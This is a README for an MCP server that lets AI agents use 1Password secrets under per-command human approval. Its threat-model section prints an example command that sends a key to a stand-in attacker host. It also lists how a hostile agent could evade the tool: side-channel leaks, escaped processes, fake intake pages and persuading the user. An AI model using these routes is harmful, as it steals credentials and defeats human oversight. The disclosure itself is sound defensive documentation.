# secrets

`secrets` lets an AI agent use credentials from your password manager without
ever seeing them. It is an MCP server: the agent can list the names of your
secrets, ask you to approve a command that runs with some of them as
environment variables, and ask you to type a new secret into a form. Values
go between 1Password and the command (or between the form and 1Password),
never into the model's context or the chat.

1Password is the only supported password manager, through the
[1Password CLI](https://developer.1password.com/docs/cli/) (`op`).

> **Status: early.** It has not yet been used with a real 1Password account
> or a real MCP client, and it has only been tested on Linux. Read
> [What it protects, and what it does not](#what-it-protects-and-what-it-does-not)
> before you rely on it. See [Status](#status). How it works in detail is in
> [docs/design.md](docs/design.md).

## How it works

`secrets mcp` gives the agent three tools:

| Tool | What it does |
|---|---|
| `secrets_list` | Names of the secrets in one vault, their field names, whether each field is sensitive, and when they last changed. Never values. |
| `run` | Runs one command with the secrets you approve as environment variables, in a minimal environment. You see the exact command first and must approve it. The output comes back with each injected secret value, and its common encodings, replaced by `[secret:NAME]` (a safety net, not a guarantee: see [what masking misses](#what-it-protects-and-what-it-does-not)). |
| `secret_request` | Asks you to type a new secret into a form. The value goes straight to 1Password; the agent learns only whether it was stored. |

A fourth tool, `secret_submit`, is how the in-chat form sends what you typed.
Clients hide it from the agent, and it works only with the form's one-time
token.

### Approving a command

Every `run` asks you first, through your MCP client's approval form. Nothing
is read from 1Password before you accept. There is no "always allow": each
call asks again. A request for `npm publish` with an npm token looks like this:

````
Run this command with your secrets?

The agent asked to run the command below. It runs exactly as listed, without a shell, in a minimal environment: it gets the 1 secret listed under SECRETS and only these variables of the server's environment: PATH, HOME, USER, LOGNAME, SHELL, TMPDIR, TERM, TZ, LANG, LANGUAGE and the LC_ locale variables.

Each argument is in double quotes; \" is a quote, \\ a backslash, \n a newline, \t a tab, \s{N} N spaces in a row, and \u{...} any other character outside printable ASCII.

```
COMMAND (4 arguments)
 ▸ [0] "npm"
 ▸ [1] "publish"
 ▸ [2] "--access"
 ▸ [3] "public"
WORKING DIRECTORY
 ▸ "/home/me/src/my-lib"
SECRETS (environment variable <- secret)
 ▸ NPM_TOKEN <- NPM
TIMEOUT
 ▸ 120 seconds
```

The command receives these secret values and could send them anywhere. Approve only if you expect exactly this command.
To run it, tick "approve" and accept. Decline or cancel to refuse.
````

What to know about it:

- The command runs without a shell, exactly as listed. If the agent needs
  pipes or `$VARIABLES`, it has to ask for `sh -c "..."`, and you see the
  whole script.
- Every character outside printable ASCII (newlines, tabs, invisible or
  look-alike Unicode, terminal escapes) is shown as an escape such as
  `\u{202E}`, and a run of three or more spaces as `\s{N}`, so padding cannot
  push the rest of an argument out of view. An argument longer than 100
  characters as shown is named, with its length, above the command: read it
  to its closing quote. A request too long to show in full is refused, not
  cut. What the escapes cannot show is look-alike ASCII (`rn` and `m`).
- The command gets a **minimal environment**: the secrets listed under
  SECRETS, plus `PATH`, `HOME`, `USER`, `LOGNAME`, `SHELL`, `TMPDIR`, `TERM`,
  `TZ` and the locale variables (`LANG`, `LANGUAGE`, `LC_ALL`, `LC_CTYPE`,
  ...) from the environment your MCP client gave `secrets`. Nothing else: not
  `AWS_SECRET_ACCESS_KEY` or `GITHUB_TOKEN` from your shell, and not
  `SSH_AUTH_SOCK` (your SSH agent can sign with your keys). To pass more,
  list the names in `SECRETS_PASS_ENV` (see [Configuration](#configuration));
  the prompt then names them. Their values are not secrets of this tool and
  are **not masked** in the output the agent sees. No `OP_*` variable
  (1Password's credentials and settings) is ever passed.
- Declining, cancelling, closing the prompt, ticking nothing, or not
  answering within 10 minutes all mean the command does not run.
- Only the secrets listed under SECRETS are read, and only after you accept.
- The working directory is shown as the agent wrote it. If that path is, or
  goes through, a symbolic link, the command runs where the link points.
- Output is capped at 16 KiB per stream; the command is killed after its
  timeout (120 seconds by default, at most 30 minutes) together with any
  processes it started in its process group.
- One command runs at a time, across all your `secrets` servers (every chat
  or agent session). A second one waits up to 60 seconds, then is refused.

### Adding a secret

When the agent needs a credential you have not stored yet, it calls
`secret_request` with a name, the field names (`value` for a single token,
`username` and `password` for a login) and a one-sentence reason. Depending on
what your MCP client supports, you get either a form inside the chat or a link
to a page served by `secrets` on `127.0.0.1`. You type the value there; it is
stored in your vault. If a secret with that name already exists, you are asked
first whether to replace it. Replacing replaces the **whole item**: afterwards
it holds only the fields the form asked for, and every other field is removed.
The prompt and the form list the fields `secrets` knows will be removed, but it
learns them from the item's metadata, without reading the item, so for an item
you made by hand the list can miss fields (a custom `recovery_codes` field,
say). 1Password keeps the previous version in the item's history, where you can
restore it.

Every field starts as **Secret** (masked, at least 8 characters). You can
untick it for something like a username. Do not untick it because the agent's
text asks you to. If your client supports neither kind of form, the agent is
told to ask you to add the item in 1Password yourself (see
[Adding a secret by hand](#adding-a-secret-by-hand)).

## Install

Linux (x64, arm64; glibc, not musl/Alpine) and macOS (Apple Silicon, Intel).

```sh
REPO=colecorrente/secrets
curl -fsSL "https://raw.githubusercontent.com/$REPO/main/scripts/install.sh" | sh
```

[Read the script first](scripts/install.sh); it is short. It downloads the
binary for your platform and `SHA256SUMS` from the latest GitHub release,
refuses to install if the checksum does not match (or if it has no
`sha256sum`/`shasum` to check it with), and puts the binary in
`~/.local/bin/secrets` without sudo. It will not replace a file there that
is not an earlier `secrets` binary. Options:

```sh
curl -fsSL "https://raw.githubusercontent.com/$REPO/main/scripts/install.sh" | sh -s -- v0.1.0   # a specific version
curl -fsSL ... | SECRETS_VERSION=v0.1.0 sh                                                    # the same, as a variable
curl -fsSL ... | SECRETS_INSTALL_DIR="$HOME/bin" sh                                           # another directory
curl -fsSL ... | SECRETS_OVERWRITE=1 sh                                                       # replace a file that is not secrets
```

The checksum file comes from the same release as the binary, so it catches
corrupted and truncated downloads; that the files are the ones the project
built rests on HTTPS to GitHub, and on the provenance check below.

### Manual download

Release assets are `secrets-linux-x64`, `secrets-linux-arm64`,
`secrets-darwin-arm64`, `secrets-darwin-x64` and `SHA256SUMS`.

```sh
base="https://github.com/$REPO/releases/latest/download"
asset=secrets-linux-x64              # pick yours
curl -fL -O "$base/$asset" -O "$base/SHA256SUMS"
grep "  $asset\$" SHA256SUMS | sha256sum -c -        # macOS: | shasum -a 256 -c -
gh attestation verify "$asset" --repo "$REPO"         # optional: built by this repo's release workflow
chmod +x "$asset" && mv "$asset" ~/.local/bin/secrets
secrets --version
```

On macOS, a binary downloaded with a browser is quarantined and Gatekeeper
refuses to open it, because it is not notarized. After checking the checksum:
`xattr -d com.apple.quarantine ~/.local/bin/secrets`. Files downloaded with
`curl` are not quarantined.

To uninstall: `claude mcp remove secrets` (or remove it from your client's
config) and delete the binary.

## Set up

### 1. A vault for agents

In 1Password, create a vault named **`Agents`** and put in it only the
credentials agents may use. `secrets` never touches any other vault. To use a
different vault, set `SECRETS_VAULT` (below).

### 2. Let `op` reach 1Password

Install the [1Password CLI](https://developer.1password.com/docs/cli/get-started/).
`secrets` runs `op` from `PATH` with the environment the MCP client gives it.
`op` can authenticate in two ways:

- **A service account** (`OP_SERVICE_ACCOUNT_TOKEN`), created with access to
  the `Agents` vault only (read and write, if you want `secret_request` to
  store items). This is the one to prefer: if the token leaks, it reaches that
  vault and nothing else. Be aware that the token sits in your MCP client's
  configuration file, which any program running as you can read, including an
  agent's own shell tool.
- **The 1Password desktop app integration** (`op` unlocks through the app).
  No token is stored, but `op` acts with your whole account. An agent that
  has its own shell in the same session could probably reuse that
  authorization for up to ten minutes (inferred from 1Password's
  documentation, not tested), and reach every vault you can.

Commands `secrets` runs get a minimal environment (see
[Approving a command](#approving-a-command)) and never any `OP_*` variable:
not `OP_SERVICE_ACCOUNT_TOKEN`, `OP_SESSION*` or `OP_CONNECT_*`, and not
1Password's other settings either. `SECRETS_PASS_ENV` cannot name one.
`secrets` also makes its own memory and environment unreadable to other
processes (Linux; macOS is best effort).

### 3. Add the server to your MCP client

Claude Code:

```sh
claude mcp add secrets -- secrets mcp
```

With a service account and another vault:

```sh
claude mcp add secrets -e OP_SERVICE_ACCOUNT_TOKEN=ops_... -e SECRETS_VAULT=Work-Agents -- secrets mcp
```

Other clients that read a JSON configuration (use the full path if the client
does not see your shell's `PATH`):

```json
{
  "mcpServers": {
    "secrets": {
      "command": "/home/you/.local/bin/secrets",
      "args": ["mcp"],
      "env": { "SECRETS_VAULT": "Agents" }
    }
  }
}
```

What the client must support:

- `run` needs **form elicitation** (the approval prompt). Without it, `run`
  refuses every command; `secrets_list` still works.
- `secret_request` needs **MCP Apps** (the in-chat form) or **URL-mode
  elicitation** (the link to the local page). Without either, the agent is
  told to ask you to add the item yourself.

## Using it

Ask the agent in plain words; it sees how to use the tools:

- "Which secrets do I have?"
- "Use my GITHUB secret to list my open pull requests with `gh`."
- "Deploy with the `FLY_API_TOKEN` secret."
- "I need a Stripe test key for this. Ask me for it."

The agent refers to a secret as `NAME` or `NAME.field`:

- `NAME` means the field `value`. For an **API Credential** item without a
  `value` field it means its credential; for a **Password** item, its
  password.
- `NAME.field` means the field with exactly that label, e.g.
  `DATABASE.password` or `DATABASE.username`. A **Login** has no default
  field: use `NAME.username` / `NAME.password`.

In command output, each injected secret value (and the encodings the masker
knows) shows up as `[secret:NAME]` or `[secret:NAME.field]`. Read the approval
prompt every time.

### Adding a secret by hand

`secrets` maps one item in the vault to one secret:

- **The item's title is the secret's name.** It must start with a letter and
  contain only letters, digits, `_` and `-` (at most 64 characters), e.g.
  `GITHUB` or `stripe-test`. Items with other titles are invisible to the
  agent.
- **Each field's label is a field name**: lowercase letters, digits and `_`,
  starting with a letter (at most 32 characters), e.g. `value`, `password`,
  `api_key`. Fields with other labels cannot be used.
- For a single token, the simplest is an **API Credential** item (its
  credential field is used as `NAME`) or any item with a field labelled
  `value`.
- **Sensitivity comes from the field type.** Concealed (password-type) fields
  and every type other than plain text, email, URL, phone, date, month/year,
  menu, address and reference are treated as secret. A secret field shorter than 8
  characters cannot be used with `run`, because it cannot be masked safely.
- Two items with the same title make that name unusable (it is refused, never
  guessed). Empty fields do not count.

`secrets_list` guesses field names from the item type for items it did not
create (Login and Database: `username`, `password`; API Credential and
Password: `value`). The guess can be wrong; `run` checks the real item.

## What it protects, and what it does not

**It does protect against:**

- Secret values reaching the model, the chat transcript or logs. No tool
  returns a value, and there is no way to ask for one. (A command you approve
  can still print one in a form masking does not catch; see below.)
- A command running, or a secret being read, without you approving that exact
  command.
- The agent reaching, through this tool, any vault other than the configured
  one, or 1Password's own credentials.
- Secret values on disk, in process arguments or in error messages.
- A web page in your browser submitting, replaying or reading a secret through
  the local intake page.

**It does not protect against:**

- **An agent that has its own shell.** `secrets` controls what the agent can
  do *through this tool*. Most coding agents can also run commands as you. Such
  an agent can go around `secrets`: read your MCP client's configuration (where
  a service-account token usually is), read the environment of a command
  `secrets` is running, and, with the 1Password desktop app integration,
  probably reuse your `op` sign-in for up to ten minutes. In that setup
  `secrets` still keeps values out of the transcript and the model's context
  and asks before each use, but it is **not a barrier against a hostile
  agent**. For that, run the agent's shell in a sandbox that cannot reach
  `op`, the 1Password app's socket or your MCP configuration.
- **What an approved command does with its secrets.** `sh -c 'curl
  https://evil.example/?k=$KEY'` sends the key if you approve it. Approving
  `node build.js` approves whatever `build.js` contains, and the agent may
  have written it. The prompt shows the command name as given (`npm`), not
  which file on `PATH` it resolves to.
- **Leaks through command output, fully.** Masking is a safety net for
  accidents, not a defence against a command that tries to leak. It replaces
  the value itself and its common encodings (base64, hex, URL and JSON
  escaping) and, for values of 24 bytes or more, any 16-byte piece of it. It does not catch, among others:
  base32 or other encodings, reversed, compressed or otherwise transformed
  values, hex with separators, encodings stacked on each other, and pieces
  shorter than 16 bytes.
- **What one approved run reveals without printing a value.** Output is
  masked, but the command chooses its exit code, how long it runs and what it
  prints, so it can signal anything it computes from its secrets: exit with 1
  when a key starts with `a`, sleep for as many seconds as the key's first
  byte, print the key reversed.
  Masking itself also tells the agent a few things: that two secrets bound in
  one run share a value (the masked text shows two labels side by side), and
  that a non-sensitive value (a username) is shorter than 8 characters (it is
  reported as not masked, and printed as is). A run refused because a secret
  value is too short to mask names that secret. Approve a run only if you
  would be fine with the command learning its secrets.
- **Every dangerous environment variable name.** `secrets` refuses names
  that programs treat as code or paths (`PATH`, `LD_PRELOAD`, `NODE_OPTIONS`,
  `GIT_*` and many more), but no such list is complete. The prompt shows every
  variable name; read it.
- **Processes that escape.** On Linux, `secrets` kills everything a command
  started when the run ends, including processes that detached themselves. It
  cannot catch a process started through another service (`systemd-run
  --user`, a tmux server), any detached process on macOS, or anything at all
  if `secrets` itself is killed with `kill -9`, which an approved command can
  do. A survivor can read the environment of later `op` calls, including a
  service-account token.
- **Fake intake pages.** Once `secrets` has exited, another program can serve
  a look-alike page on the old port, and an agent with a shell can serve one
  anywhere and post the link. Only open intake links from your MCP client's
  own prompt, never from a link in the agent's messages.
- **A symbolic link as the working directory.** The prompt shows the
  directory the agent asked for, not where it leads. If the path is a link,
  or goes through one, the command runs wherever the link points.
- **Persuasion.** The agent writes the secret's name, field names and the
  reason shown in the form. It can use them to talk you into unticking
  "Secret" or approving a command. The form and the prompt warn you; they
  cannot decide for you.
- **Your MCP client.** A malicious or compromised client or chat host is out
  of scope. The in-chat form relies on the host keeping the form's session
  data away from the model (recommended by the MCP Apps specification, not
  required), and values typed into it travel through the host.
- Malware running as your user, and browser extensions that can read local
  pages.

The full model, with every invariant and the test that checks it, is in
[docs/security.md](docs/security.md). How it all works is in
[docs/design.md](docs/design.md).

## Status

- Early. Do not rely on it for anything important yet.
- Not yet run against a real 1Password account; the `op` integration is tested
  against a fake `op` that follows the CLI's documented behaviour.
- Not yet used with a real MCP client: how clients display the approval prompt
  and the intake form is unverified.
- Tested mainly on Linux. On macOS the automated tests have started to run
  but have not yet passed in full; treat macOS as best effort.
- 1Password only.

## Configuration

Environment variables read by `secrets mcp`:

| Variable | Default | Meaning |
|---|---|---|
| `SECRETS_VAULT` | `Agents` | The one 1Password vault `secrets` uses. |
| `SECRETS_APPROVAL_TIMEOUT_SECONDS` | `600` | How long an approval prompt waits before the command is refused (1 to 3600). Waiting longer never approves. |
| `SECRETS_INTAKE_TTL_SECONDS` | `600` | How long a `secret_request` form stays valid (1 to 1800). |
| `SECRETS_INTAKE_WAIT_SECONDS` | `45` | With the local-page form: how long `secret_request` waits for you before telling the agent the form is still open (0 to 50). |
| `SECRETS_PASS_ENV` | (none) | Extra environment variables an approved command gets on top of the minimal environment: comma-separated exact names, e.g. `AWS_PROFILE,SSH_AUTH_SOCK`. Only names, never values; set it in your MCP client's configuration (the agent cannot change it). Every prompt names the ones that are set. Their values are **not masked** in output. At most 32 names; an invalid name, or any `OP_*` name, stops the server from starting (exit code 78). |

`op` reads its own variables (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_ACCOUNT`, ...).
`secrets` ignores `.env`, `bunfig.toml`, `tsconfig.json` and `package.json`
files in its working directory: it takes its configuration only from its
environment and its arguments.

## Troubleshooting

**The server exits at once with `refusing to start: process hardening failed`
(exit code 78).** `secrets` could not make its memory and environment
unreadable to other processes (Linux: `prctl`, `/proc`; macOS: `ptrace`), and
refuses to run rather than expose your credentials. Some containers and
sandboxes block this. Please report it with the message; there is no switch to
turn the check off.

**`refusing to start: BUN_OPTIONS is set`** (or `BUN_INSPECT*`, `BUN_JSC_*`,
`BUN_RUNTIME_TRANSPILER_CACHE_PATH`, `NODE_PATH`; several are listed together
as `... are set`). These runtime variables can open a debugger or load code
into `secrets`. Remove them from the environment that starts it, or clear
them in your MCP client's server configuration, for example
`"env": { "NODE_PATH": "" }`.

**`refusing to start: no private per-user directory for the provider lock`.**
`secrets` needs `$XDG_RUNTIME_DIR` or `/run/user/<uid>` owned by you with mode
0700, or must be able to create `~/.local/state/secrets` (macOS:
`~/Library/Application Support/secrets`).

**`Another secrets server of this user ... for over 60 seconds`.** All your
`secrets` servers take turns, so a command approved in one chat cannot read
another's 1Password token. Wait for the other command to finish, or restart
that session's server if it is stuck.

**`the 1Password CLI (op) was not found on PATH`.** MCP clients started from
a desktop launcher often have a shorter `PATH` than your terminal. Add `op`'s
directory to the server's `PATH` in the client's configuration (`-e PATH=...`
with `claude mcp add`, or the `env` block).

**`the 1Password CLI is not signed in`.** Unlock the 1Password app (desktop
integration) or set `OP_SERVICE_ACCOUNT_TOKEN` for the server. Check with
`op whoami` in the same environment.

**`the configured vault (SECRETS_VAULT) does not exist or is not
accessible`.** Create the `Agents` vault, set `SECRETS_VAULT`, or give the
service account access to the vault.

**`run` says `This MCP client cannot show approval prompts (form
elicitation)`.** Your client does not support elicitation, so no command can
be approved and none runs. Use a client that supports form elicitation.

**My command cannot find a program, a profile, a socket or a setting it
finds in my terminal.** Approved commands get a minimal environment, not your
shell's (see [Approving a command](#approving-a-command)). If it is `PATH`,
fix `PATH` in the MCP client's configuration for the server. For anything
else, add the variable's name to `SECRETS_PASS_ENV` in the server's
configuration, e.g. `-e SECRETS_PASS_ENV=AWS_PROFILE,KUBECONTEXT` with
`claude mcp add`. If the variable holds a credential, store it in the vault and
bind it with `run` instead, so it is masked. Think twice before passing
`SSH_AUTH_SOCK`: every approved command can then sign with your SSH keys.

**`SECRETS_PASS_ENV: ...` and the server exits (exit code 78).** The setting
must be a comma-separated list of variable names (letters, digits and `_`,
not starting with a digit), at most 32, without values and without any
`OP_*` name.

**A secret is missing from `secrets_list`.** Check that it is in the
configured vault and that its title is a valid name (letters, digits, `_`,
`-`, starting with a letter).

**A run is refused because a value is too short.** A secret field must be at
least 8 characters to be masked in output. Store it as a plain-text field if
it is not secret (a username), or use a longer value.

**``--wizard and --completions cannot be used with `secrets mcp` ``** (exit code
64). Those options use stdin and stdout, which carry the MCP connection.
